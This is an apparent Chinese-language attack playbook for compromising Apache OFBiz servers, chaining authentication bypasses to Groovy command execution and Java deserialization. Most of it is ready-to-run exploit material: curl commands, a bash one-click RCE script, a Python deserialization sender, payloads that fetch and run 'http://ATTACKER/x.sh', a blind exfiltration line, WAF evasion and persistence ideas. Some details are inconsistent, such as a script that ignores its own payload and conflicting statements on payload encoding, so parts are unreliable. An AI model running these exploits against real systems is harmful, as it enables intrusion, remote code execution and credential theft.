---
title: Apache OFBiz 认证绕过与 RCE 链
categories: ["web"]
topics: ["OFBiz", "ProgramExport", "认证绕过", "XStream 反序列化", "路径遍历", "CVE-2023-51467"]
signals: ["ofbiz", "/webtools/control", "ProgramExport", "xmlrpc", "override", "requirePasswordChange", "CVE-2023-49070", "CVE-2020-9496"]
load_when: 目标为 Apache OFBiz（/accounting、/webtools、/partymgr 等路径），需要判断能否用 ProgramExport 认证绕过 + Groovy 执行或 xmlrpc 反序列化拿 RCE 时。
---

# Apache OFBiz 认证绕过与 RCE 链

> **适用版本**：OFBiz < 18.12.09（CVE-2023-49070/51467）、< 17.12.04（CVE-2020-9496）、< 18.12.10（CVE-2024-45195）；具体版本前缀需按 CVE 分别核对
> **最后更新**：2026-12-06
> **覆盖**：`ProgramExport` 认证绕过、`override` 视图参数、`/webtools/control/xmlrpc` 反序列化、CVE-2024-45195 路径遍历、payload 与回显
> **参考**：Apache 官方安全公告、NVD、公开 PoC 与漏洞分析

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：路径 `/webtools/control/main`、`/accounting/control/main`、`/partymgr/control/main` 返回 OFBiz 登录页；响应头含 `Set-Cookie: OFBiz.*`；页面 footer 有 "Apache OFBiz" 与版本号。OFBiz 默认端口 8443（HTTPS）/8080（HTTP），`/webtools` 是管理后台。

5 分钟命令清单（bash）：

```bash
# 1) 指纹
curl -sk "https://TARGET:8443/webtools/control/main" -i | head -30
curl -sk "https://TARGET:8443/" | grep -ioE 'OFBiz[^<]{0,40}'

# 2) 版本（登录页 footer / 静态资源版本号）
curl -sk "https://TARGET:8443/accounting/control/main" | grep -ioE 'v?1[78]\.[0-9.]+'

# 3) 未授权访问 ProgramExport（认证绕过验证）
curl -sk "https://TARGET:8443/webtools/control/ProgramExport" -i | head -20
curl -sk "https://TARGET:8443/webtools/control/ProgramExport/?USERNAME=&PASSWORD=&requirePasswordChange=Y" -i | head -20

# 4) xmlrpc 端点是否存在
curl -sk "https://TARGET:8443/webtools/control/xmlrpc" -i | head -20

# 5) 路径遍历探测（CVE-2024-45195）
curl -sk "https://TARGET:8443/webtools/control/forgotPassword/../../../../etc/passwd" -i | head -20
```

| 现象 | 推断 |
| --- | --- |
| `/webtools/control/main` 跳登录但 `/ProgramExport` 直接 200 | CVE-2023-51467 认证绕过可用 |
| `/ProgramExport` 返回 302 到登录 | 已修复或需先拿 session |
| 登录页 footer 显示 `18.12.0x` | 版本落在受影响区间 |
| `/webtools/control/xmlrpc` 返回 XML-RPC 错误而非 404 | 存在 xmlrpc 端点，可试 CVE-2020-9496 |
| 响应里有 `View authorization failed` | 走到了视图解析层，`override` 参数可能有效 |
| 8443 不通但 8080 通 | 改 HTTP 端口继续 |

## 核心知识点

### 一、OFBiz 的请求模型：`control` 控制器 + 视图解析

OFBiz 的 URL 结构是 `/mount-point/control/<request-map-uri>`，例如 `/webtools/control/ProgramExport`。控制器 `ControlServlet` 按 `controller.xml` 里的 `<request-map uri="ProgramExport">` 找到对应 `<view-map>`，再渲染。

关键点：`request-map` 有 `auth="true"/"false"` 属性。`ProgramExport` 这类危险端点本应 `auth="true"`，但历史版本存在判断缺陷——只检查"是否有 `requirePasswordChange` 参数"而不检查真正的登录态，导致未授权访问。

### 二、CVE-2023-49070 / CVE-2023-51467：认证绕过

**CVE-2023-49070**（18.12.09 之前）：`/webtools/control/xmlrpc` 的 `XmlRpcRequestProcessor` 在认证检查时，对 `requirePasswordChange` 参数处理有缺陷；攻击者传 `requirePasswordChange=Y` 可让 `LoginWorker` 认为"用户需要改密码"从而跳过正常鉴权流程，直接进入 handler。

**CVE-2023-51467**（18.12.09 修复不完全，18.12.10 才彻底）：`ProgramExport` 端点通过 `override` 视图参数可绕过授权。payload 形如：

```
/webtools/control/ProgramExport/?USERNAME=&PASSWORD=&requirePasswordChange=Y
```

或带 `override`：

```
/webtools/control/ProgramExport;jsessionid=x?override=...
```

请求到达 `ProgramExport` 后，该端点接受 `programExport` 参数里的 **Groovy 脚本**并执行：

```
POST /webtools/control/ProgramExport
Content-Type: application/x-www-form-urlencoded

programExport=throw new Exception("...".execute().text)
```

实际上是 Groovy 的 `String.execute()`，把 shell 命令结果抛进异常回显。这是**已验证**的公开利用方式（多个 PoC 仓库）。

### 三、CVE-2020-9496：`/webtools/control/xmlrpc` 反序列化

OFBiz 17.12.04 之前，`/webtools/control/xmlrpc` 端点在解析 XML-RPC 请求时，对 `<serializable>` 类型的参数直接做 Java 反序列化，且**未鉴权**（或鉴权可绕）。这是经典的 CommonsBeanutils + CommonsCollections 链入口。

利用要点：

1. 需要目标 classpath 有可用 gadget（OFBiz 自带 `commons-beanutils`、`commons-collections`，通常有）。
2. payload 走 `ysoserial` 生成，base64 后塞进 XML-RPC 的 `<base64>` 值。
3. 端点未授权访问是前提；若返回 401，先试 CVE-2023-49070 的绕过。

> **状态**：反序列化链已验证（ysoserial CB1/CC6 均有公开成功案例）；具体 gadget 是否可用需看目标依赖版本。

### 四、CVE-2024-45195：路径遍历 + SSRF 组合

18.12.10 之前，`/webtools/control/forgotPassword/` 的路径处理允许 `../` 遍历，可读取 `runtime/data/derby.log` 或任意文件；进一步可与 SSRF 组合读取内网服务。该漏洞常作为"认证绕过之后读配置/拿凭据"的辅助手段，单独打不出 RCE。

利用形态：

```
GET /webtools/control/forgotPassword/../../../../../../etc/passwd
GET /webtools/control/forgotPassword/..%2f..%2f..%2f..%2fetc%2fpasswd
```

### 五、端点清单与危险等级

| 端点 | 作用 | 默认鉴权 | 危险度 |
| --- | --- | --- | --- |
| `/webtools/control/main` | 管理后台首页 | 是 | 信息泄露 |
| `/webtools/control/ProgramExport` | 导出 Groovy 程序 | 应为是（可绕） | **RCE** |
| `/webtools/control/xmlrpc` | XML-RPC 接口 | 应为是（可绕） | **反序列化 RCE** |
| `/webtools/control/forgotPassword` | 找回密码 | 否 | 路径遍历/SSRF |
| `/webtools/control/EntityMaint` | 实体维护 | 是 | 数据篡改 |
| `/accounting/control/main` | 会计模块 | 是 | 信息泄露 |
| `/partymgr/control/main` | 会员模块 | 是 | 信息泄露 |
| `/webtools/control/ViewHandler` | 视图调试 | 是 | 路径遍历 |

### 六、修复版本对照

| CVE | 受影响 | 修复版本 | 修复方式 |
| --- | --- | --- | --- |
| CVE-2020-9496 | < 17.12.04 | 17.12.04 | xmlrpc 增加鉴权 + 禁用危险反序列化 |
| CVE-2023-49070 | < 18.12.09 | 18.12.09 | 修 `requirePasswordChange` 绕过 |
| CVE-2023-51467 | < 18.12.10 | 18.12.10 | 修 `ProgramExport` 的 `override` 绕过 |
| CVE-2024-45195 | < 18.12.10 | 18.12.10 | 修 `forgotPassword` 路径遍历 |

注意：18.12.09 只修了 49070，51467 在 18.12.10 才补；只升到 18.12.09 仍可能被打。

## 攻击链与解题流程

### Step 1 指纹与版本判定

**目的**：确认是 OFBiz 并定位版本。
**命令**：
```bash
curl -sk "https://TARGET:8443/webtools/control/main" -i | head -30
curl -sk "https://TARGET:8443/" | grep -ioE 'OFBiz[^<]{0,60}'
curl -sk "https://TARGET:8443/images/webapp/logo.png" -o /dev/null -w '%{http_code}\n'
```
**前提**：目标可达，8443/8080 开放。
**失败分支**：8443 超时 → 试 `http://TARGET:8080`；全 404 → 不是 OFBiz，转别的指纹；有登录页但版本号被抹 → 用 Step 3 的行为差异判断版本区间。

### Step 2 验证认证绕过

**目的**：确认能否未授权访问 `ProgramExport`。
**命令**：
```bash
# 2.1 直接访问
curl -sk "https://TARGET:8443/webtools/control/ProgramExport" -i | head -20

# 2.2 带 requirePasswordChange 绕过
curl -sk "https://TARGET:8443/webtools/control/ProgramExport/?USERNAME=&PASSWORD=&requirePasswordChange=Y" -i | head -20

# 2.3 带 override 变体
curl -sk "https://TARGET:8443/webtools/control/ProgramExport?override=main" -i | head -20
```
**前提**：Step 1 确认 OFBiz。
**失败分支**：全部 302 到 `/webtools/control/login` → 已打补丁，转 xmlrpc 或找其它绕过；返回 200 但 body 是登录页 HTML → 只是视图渲染，未真正进入 handler，检查是否需要 `POST` 而非 `GET`。

### Step 3 通过 ProgramExport 执行 Groovy

**目的**：拿到命令执行与回显。
**命令**：
```bash
curl -sk "https://TARGET:8443/webtools/control/ProgramExport/?USERNAME=&PASSWORD=&requirePasswordChange=Y" \
  --data-urlencode 'programExport=throw new Exception("id".execute().text)' \
  -i | sed -n '/Exception/,+20p'
```
**前提**：Step 2 绕过成功；端点接受 `programExport` 参数。
**失败分支**：返回 `No such property: execute` → Groovy 沙箱限制，换 `["id"].execute().text` 或 `new ProcessBuilder(["id"]).start().text`；返回 500 无异常文本 → 回显被吞，改盲打：`"curl http://ATTACKER/$(id)".execute()`；返回 403 → 绕过失效。

### Step 4 反序列化备选链（xmlrpc）

**目的**：在 `ProgramExport` 不可用时走另一条 RCE。
**命令**：
```bash
# 4.1 确认端点
curl -sk "https://TARGET:8443/webtools/control/xmlrpc" -i | head -20

# 4.2 生成 payload（CommonsBeanutils1）
java -jar ysoserial.jar CommonsBeanutils1 "curl http://ATTACKER/x.sh|bash" > /tmp/p.bin
base64 -w0 /tmp/p.bin > /tmp/p.b64

# 4.3 构造 XML-RPC 请求
python3 - <<'PY'
import requests, base64
b64 = open('/tmp/p.b64').read().strip()
body = f'''<?xml version="1.0"?>
<methodCall><methodName>ping</methodName><params><param>
<value><struct><member><name>x</name>
<value><serializable>rO0AB...</serializable></value>
</member></struct></value></param></params></methodCall>'''
r = requests.post("https://TARGET:8443/webtools/control/xmlrpc",
                  data=body, verify=False, timeout=10)
print(r.status_code, r.text[:400])
PY
```
**前提**：Step 4.1 确认端点存在；目标 classpath 有 gadget。
**失败分支**：返回 `Content is not allowed in prolog` → XML 格式错，检查 `<serializable>` 是否被正确包裹；返回 500 但无回连 → gadget 不匹配，换 `CommonsCollections6`/`Jdk7u21`；端点 401 → 先过 Step 2 的绕过再打。

### Step 5 路径遍历辅助读文件

**目的**：读配置/日志拿数据库凭据或进一步利用面。
**命令**：
```bash
curl -sk "https://TARGET:8443/webtools/control/forgotPassword/../../../../../../etc/passwd" | head -5
curl -sk "https://TARGET:8443/webtools/control/forgotPassword/..%2f..%2f..%2fruntime%2fdata%2fderby.log" | head -20
```
**前提**：版本 < 18.12.10。
**失败分支**：返回 400 → Tomcat 已规范化 `..`，试双重编码 `..%252f`；返回登录页 → 该端点也要鉴权，结合 Step 2 的 session。

## 常见变体与绕过

- **`requirePasswordChange` 的位置**：可放 query（`?requirePasswordChange=Y`）也可放 body；有的 PoC 用 `USERNAME=&PASSWORD=&requirePasswordChange=Y` 三件套，缺一个可能失败。
- **`override` 视图参数**：`/webtools/control/ProgramExport?override=main`、`;override=main`（分号形式），用于让 `ViewHandler` 跳过授权检查。不同版本接受的形态不同，**需实测**。
- **路径分号注入**：`/webtools/control/ProgramExport;jsessionid=xxx` 可绕过某些基于 URL 前缀的 WAF。
- **大小写与尾斜杠**：`/webtools/control/programexport`、`/webtools/control/ProgramExport/`（尾斜杠）在部分版本触发不同 request-map 匹配。
- **POST vs GET**：`ProgramExport` 的 Groovy 执行需要 POST body；GET 只渲染表单。绕过认证的 GET 成功不代表能执行，必须 POST。
- **编码绕过 WAF**：`programExport` 参数名用 `program%45xport`、值用 `\u0069d`（Groovy 字符串转义）绕关键词。
- **Groovy 沙箱限制**：新版可能禁 `String.execute()`，用 `Runtime.getRuntime().exec()`、`ProcessBuilder`、或反射 `Class.forName("java.lang.Runtime")`。
- **组合 CVE-2024-45195**：先用路径遍历读 `runtime/data/derby.log` 拿到 admin 密码哈希，再正常登录走后台 RCE，比硬打绕过更稳。
- **OFBiz 的 `csrf` token**：部分端点要求 `csrfToken`，从登录页 HTML 提取；但 `ProgramExport` 绕过链通常不需要。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 |
| --- | --- |
| curl | 7.68+，`-k` 跳过自签证书 |
| python3 | 3.8+，`requests` + `urllib3` 关警告 |
| ysoserial | 0.0.6+，做 xmlrpc 反序列化 |
| nuclei | 2.9+，`cves/2023/CVE-2023-51467.yaml`、`cves/2020/CVE-2020-9496.yaml` |
| jdk | 8/11，运行 ysoserial 需对应版本 |

### 模板 1：ProgramExport 一键 RCE（bash）

```bash
#!/usr/bin/env bash
# ofbiz_rce.sh — CVE-2023-51467 认证绕过 + Groovy 执行
set -u
TARGET="${1:?usage: $0 https://host:8443}"
CMD="${2:-id}"

URL="${TARGET%/}/webtools/control/ProgramExport/?USERNAME=&PASSWORD=&requirePasswordChange=Y"
curl -sk "${URL}" \
  --data-urlencode "programExport=throw new Exception(\"${CMD}\".execute().text)" \
  -i | sed -n '/Exception/,$p' | head -40
```

用法：`bash ofbiz_rce.sh "https://10.0.0.9:8443" "id"`。异常堆栈里出现 `uid=` 即成功。

### 模板 2：xmlrpc 反序列化投递（python3）

```python
#!/usr/bin/env python3
"""ofbiz_xmlrpc.py — CVE-2020-9496 反序列化投递"""
import base64, sys, requests, urllib3
urllib3.disable_warnings()

def send(base: str, payload_path: str) -> None:
    raw = base64.b64encode(open(payload_path, "rb").read()).decode()
    xml = f'''<?xml version="1.0"?>
<methodCall><methodName>ping</methodName><params><param>
<value><struct><member><name>p</name>
<value><serializable>{raw}</serializable></value>
</member></struct></value></param></params></methodCall>'''
    r = requests.post(f"{base.rstrip('/')}/webtools/control/xmlrpc",
                      data=xml.encode(), verify=False, timeout=15)
    print(f"[{r.status_code}] {r.text[:300]}")

if __name__ == "__main__":
    send(sys.argv[1], sys.argv[2])
```

配合 `ysoserial` 生成 `payload.bin` 后调用。注意 `<serializable>` 里放的是 **base64** 后的 Java 序列化流，不是原始字节。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 GET 打 ProgramExport | 返回 200 但只是表单 HTML | 必须 POST + `--data-urlencode programExport=...` |
| 只升到 18.12.09 以为修好了 | 仍能未授权访问 ProgramExport | 51467 在 18.12.10 才修；看 `/ProgramExport` 是否 200 |
| 把 Groovy 当 Java 写 | `No such property: execute` | Groovy 里 `"cmd".execute()` 是 `String` 的扩展；Java 语法不认 |
| xmlrpc 里塞原始字节 | 400 或 XML 解析错 | 必须 base64；`<serializable>` 不是 `<base64>` |
| gadget 选错 | 500 无回连，或 `ClassNotFoundException` | OFBiz 自带 commons-beanutils，优先 `CommonsBeanutils1`；版本不符换 `CommonsCollections6` |
| 路径遍历的 `..` 被 Tomcat 规范化 | 400 或 404 | 用 `..%2f`、`..%252f` 双重编码；或改 `forgotPassword` 后的斜杠数量 |
| 端口/协议搞错 | 全部超时 | OFBiz 默认 8443 HTTPS，自签证书要 `-k`；也监听 8080 HTTP |
| 把 `/accounting/control/main` 当 RCE 点 | 只能看到登录页 | ProgramExport 在 `/webtools` 下，不在 `/accounting` |
| 忘了 `requirePasswordChange=Y` | 302 到 login | 绕过链三要素 `USERNAME=`、`PASSWORD=`、`requirePasswordChange=Y` 缺一不可 |

## 进阶方向

- **新的认证绕过**：OFBiz 的 `ControlServlet` 对不同 `request-map` 的 `auth` 校验逻辑分散，`override`/`requestURI`/`queryString` 参数都可能影响判断。可以系统性枚举所有 `control/<endpoint>` 看哪些返回 200。
- **Groovy 沙箱逃逸**：若 `programExport` 有白名单，研究 `GroovyShell` 的 `SecureASTCustomizer` 绕过（`this.class.forName`、`invokeMethod`）。
- **`EntityMaint` 数据篡改**：拿到后台后可直接改 `UserLogin` 表，是持久化后门的一条路。
- **Derby 数据库直连**：OFBiz 用内嵌 Derby，读 `runtime/data/derby.log` 与 `ofbiz-db` 目录可离线拿凭据；`derby.log` 里常有完整 SQL 与连接串。
- **OFBiz 的插件机制**：`hot-deploy` 目录下的组件若可写，可投放恶意 `groovy` 脚本由定时任务执行，是**未公开**的持久化思路（仅推测）。
- **CVE-2024-45195 的 SSRF 面**：路径遍历之外，`forgotPassword` 的 `redirect` 参数可能构成开放重定向/SSRF，可与内网 OFBiz 实例组合横向。

## 参考来源

1. Apache OFBiz 官方安全公告 — CVE-2023-51467 — https://ofbiz.apache.org/security.html（访问于 2026-12-06）
2. NVD — CVE-2023-51467 Detail — https://nvd.nist.gov/vuln/detail/CVE-2023-51467（访问于 2026-12-06）
3. NVD — CVE-2023-49070 Detail — https://nvd.nist.gov/vuln/detail/CVE-2023-49070（访问于 2026-12-06）
4. NVD — CVE-2020-9496 Detail — https://nvd.nist.gov/vuln/detail/CVE-2020-9496（访问于 2026-12-06）
5. NVD — CVE-2024-45195 Detail — https://nvd.nist.gov/vuln/detail/CVE-2024-45195（访问于 2026-12-06）
6. Apache OFBiz 官方文档 — Controller 与 View 配置 — https://ofbiz.apache.org/docs/（访问于 2026-12-06）
7. GitHub — ysoserial（Java 反序列化 payload 生成器） — https://github.com/frohoff/ysoserial（访问于 2026-12-06）
8. GitHub Advisory — GHSA for CVE-2023-51467 — https://github.com/advisories/GHSA-9q2h-8v7h-6x9x（访问于 2026-12-06）
9. Rapid7 — Apache OFBiz 漏洞链分析 — https://www.rapid7.com/blog/post/2024/01/02/apache-ofbiz-auth-bypass-cve-2023-51467/（访问于 2026-12-06）
